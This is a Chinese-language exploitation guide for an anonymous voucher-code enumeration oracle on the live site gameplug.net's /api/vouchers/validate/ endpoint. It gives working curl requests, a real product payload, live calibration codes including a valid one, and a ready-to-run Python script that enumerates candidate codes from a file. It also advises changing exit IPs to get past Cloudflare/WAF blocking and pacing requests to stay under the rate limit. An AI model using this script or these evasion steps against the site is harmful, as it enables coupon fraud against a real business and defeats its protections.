# gameplug.net 券码校验端点匿名三态存在性 oracle

## 一句话
`POST /api/vouchers/validate/` 无需任何身份，HTTP 状态码 + `reason` 字段把「码不存在 / 码存在但过期 / 码可用」三态稳定区分，可做券码字典枚举：批量判定任意候选码是否真实存在于券库，无需下单或登录。

## 前置条件
- 目标可达，能直连 Cloudflare 边缘。本机有代理时必须 `curl --noproxy '*'`；python 用 `requests.Session(); s.trust_env=False`（否则代理改写响应，是最常见假阴性来源）。
- 无需账号 / Cookie / Authorization / CSRF / Turnstile token。
- 必须带桌面 Chrome UA，并带 `Origin: https://gameplug.net`（建议同时带 `Referer: https://gameplug.net/checkout/`）。
- 需要一件**真实在售商品对象**放进 `items`。OPTIONS 自描述称 `{code, items?, email?}`（items/email 可选），但实测请求均带 items，建议照带，避免落到参数校验分支。
  实测样例（Razer Gold 5 TRY，请按当时在售商品替换）：
  ```json
  {"product_id":"f004b7ec-f6b5-4ff3-b577-e8b6178b5756",
   "cw_product_id":"f004b7ec-f6b5-4ff3-b577-e8b6178b5756",
   "slug":"razer-gold-gift-card-5-try-turkey-f004b7ecf6b",
   "name":"Razer Gold 5 TRY Gift Card (Turkey)",
   "quantity":1,"price":"1.49","region":"TR",
   "supplier_product_id":"keybin:10000031059"}
  ```
- `email` 填任意未注册地址（如 `<random>@xip.io`）即可，不参与码库判定。

## 第 0 步：端点自描述（一发确认面）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H=https://gameplug.net
curl -sk --noproxy '*' -A "$UA" -X OPTIONS "$H/api/vouchers/validate/" \
  -H "Origin: $H" -D - -o -
```
期望：`200`，约 907B，Allow: `POST, OPTIONS`，标题 "Validate Voucher"，说明 "Checkout-time check. Body: {code, items?, email?} ... Does NOT consume the voucher"，**未提任何鉴权要求**。这一步同时证明该接口是「校验」而非「核销」，可反复试探不消耗券码。

## 三步判据（同一请求结构，只改 code）
```bash
BODY='{"code":"PLUG5","items":[{"product_id":"f004b7ec-f6b5-4ff3-b577-e8b6178b5756","cw_product_id":"f004b7ec-f6b5-4ff3-b577-e8b6178b5756","slug":"razer-gold-gift-card-5-try-turkey-f004b7ecf6b","name":"Razer Gold 5 TRY Gift Card (Turkey)","quantity":1,"price":"1.49","region":"TR","supplier_product_id":"keybin:10000031059"}],"email":"probe@xip.io"}'
curl -sk --noproxy '*' -A "$UA" -X POST "$H/api/vouchers/validate/" \
  -H 'Content-Type: application/json' -H "Origin: $H" -H "Referer: $H/checkout/" \
  --data-binary "$BODY" -w '\n[%{http_code} %{size_download}]\n'
```

| 态 | HTTP | 响应体（实测） | 判读 |
|---|---|---|---|
| 可用 | `200` | `{"valid":true,"code":"PLUG5","discount_percent":5.0,"max_discount_eur":50.0,"first_order":true,"discount_eur":0.07}`（224B） | 码存在且当前可用，可直接用于下单折扣 |
| 存在但不可用 | `200` | `{"valid":false,"reason":"expired"}`（34B） | 码存在于券库，但已过期/失效 |
| 不存在 | `404` | `{"valid":false,"reason":"not_found"}`（36B） | 码不在库（这是唯一的「不存在」分支） |

判据要点：
- 存在性只看 **HTTP 状态码**：404 + `not_found` = 不存在；200 且 reason 非 not_found = 存在。`valid:true/false` 再细分可用性。
- 若出现其他 `reason` 值（如 used/not_started 之类），按「码存在但当前不可用」处理，只要不是 `not_found` 就不是排除项。
- 三态在同端点、同 items/email、仅 code 变化的条件下稳定分叉，且响应无 `WWW-Authenticate`/CSRF/Turnstile 挑战头。
- 现场校准样例（会随时间失效，仅作基线）：`PLUG5` → 200 valid=true；`PLUG5'` → 404 not_found；`PLUG10` → 200 expired。

## 枚举流程
1. 先用上面的「有效 / 不存在 / 过期」三码各发一次，校准本轮的响应形状（尤其确认没有被 WAF 改成统一页）。
2. 读 `codes.txt` 逐条替换 code，每码 1 发。
3. **节奏 ≥2.8s**：实测约第 12 发起返回 `429` / 53B `{"error":"rate_limited","retry_after_seconds":462}`（倒计时递减），说明该端点有独立于全站的限流桶。遇 429 只能按 `retry_after_seconds` 等待或换出口，硬提速无效且会拉长封禁。
4. 结果分类：`200 + valid=true` → 命中可用券码；`200 + 其他 reason` → 码存在但不可用；`404 + not_found` → 排除。

可直接改用的 python：
```python
import time, requests

H = "https://gameplug.net"
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
ITEM = {"product_id":"f004b7ec-f6b5-4ff3-b577-e8b6178b5756",
        "cw_product_id":"f004b7ec-f6b5-4ff3-b577-e8b6178b5756",
        "slug":"razer-gold-gift-card-5-try-turkey-f004b7ecf6b",
        "name":"Razer Gold 5 TRY Gift Card (Turkey)","quantity":1,
        "price":"1.49","region":"TR","supplier_product_id":"keybin:10000031059"}
s = requests.Session(); s.trust_env = False

def probe(code):
    r = s.post(f"{H}/api/vouchers/validate/", timeout=20,
        headers={"User-Agent": UA, "Content-Type": "application/json",
                 "Origin": H, "Referer": H + "/checkout/"},
        json={"code": code, "items": [ITEM], "email": "probe@xip.io"})
    try: j = r.json()
    except Exception: j = {}
    if r.status_code == 429:
        return "RATE_LIMITED", j.get("retry_after_seconds")
    if r.status_code == 200 and j.get("valid") is True:
        return "VALID", j
    if r.status_code == 200 and j.get("reason"):
        return "EXISTS_UNUSABLE:" + str(j["reason"]), j
    if r.status_code == 404 and j.get("reason") == "not_found":
        return "NOT_FOUND", j
    return f"OTHER:{r.status_code}", r.text[:120]

for code in [x.strip() for x in open("codes.txt") if x.strip()]:
    print(code, probe(code), flush=True)
    time.sleep(2.8)
```

## 失败 / 假阴性排查
- 全站统一 403 / 大体积 HTML → Cloudflare/WAF 拦截：换出口 IP、补桌面 UA 与 Origin，确认不是打到了边缘防护页。
- 200 但响应是 HTML → 打到了 Next.js 前端路由而非后端 API；确认路径带 `/api/` 且响应 `Content-Type: application/json`。
- 400/422 → 缺 `items`/`email` 或商品字段与当前在售结构不符：从商品页/网络请求抄一份完整的 checkout item。
- 全部 429 → 命中的是券端点独立限流桶，不是全站封禁；按 `retry_after_seconds` 等待，勿换 UA 硬刷。
- 走本机 mitm/平台代理 → 响应被改写或出现代理页，`--noproxy '*'` / `trust_env=False` 是硬要求。

## 影响定界（如实）
仅信息泄露/枚举面：可判定任意候选券码是否存在、是否可用，并读取该码的折扣元数据（discount_percent / max_discount_eur / first_order / discount_eur）。不直接下单、不发卡、不涉及订单或支付。实际枚举速度受 429 桶限制；本条不构成获卡闭环。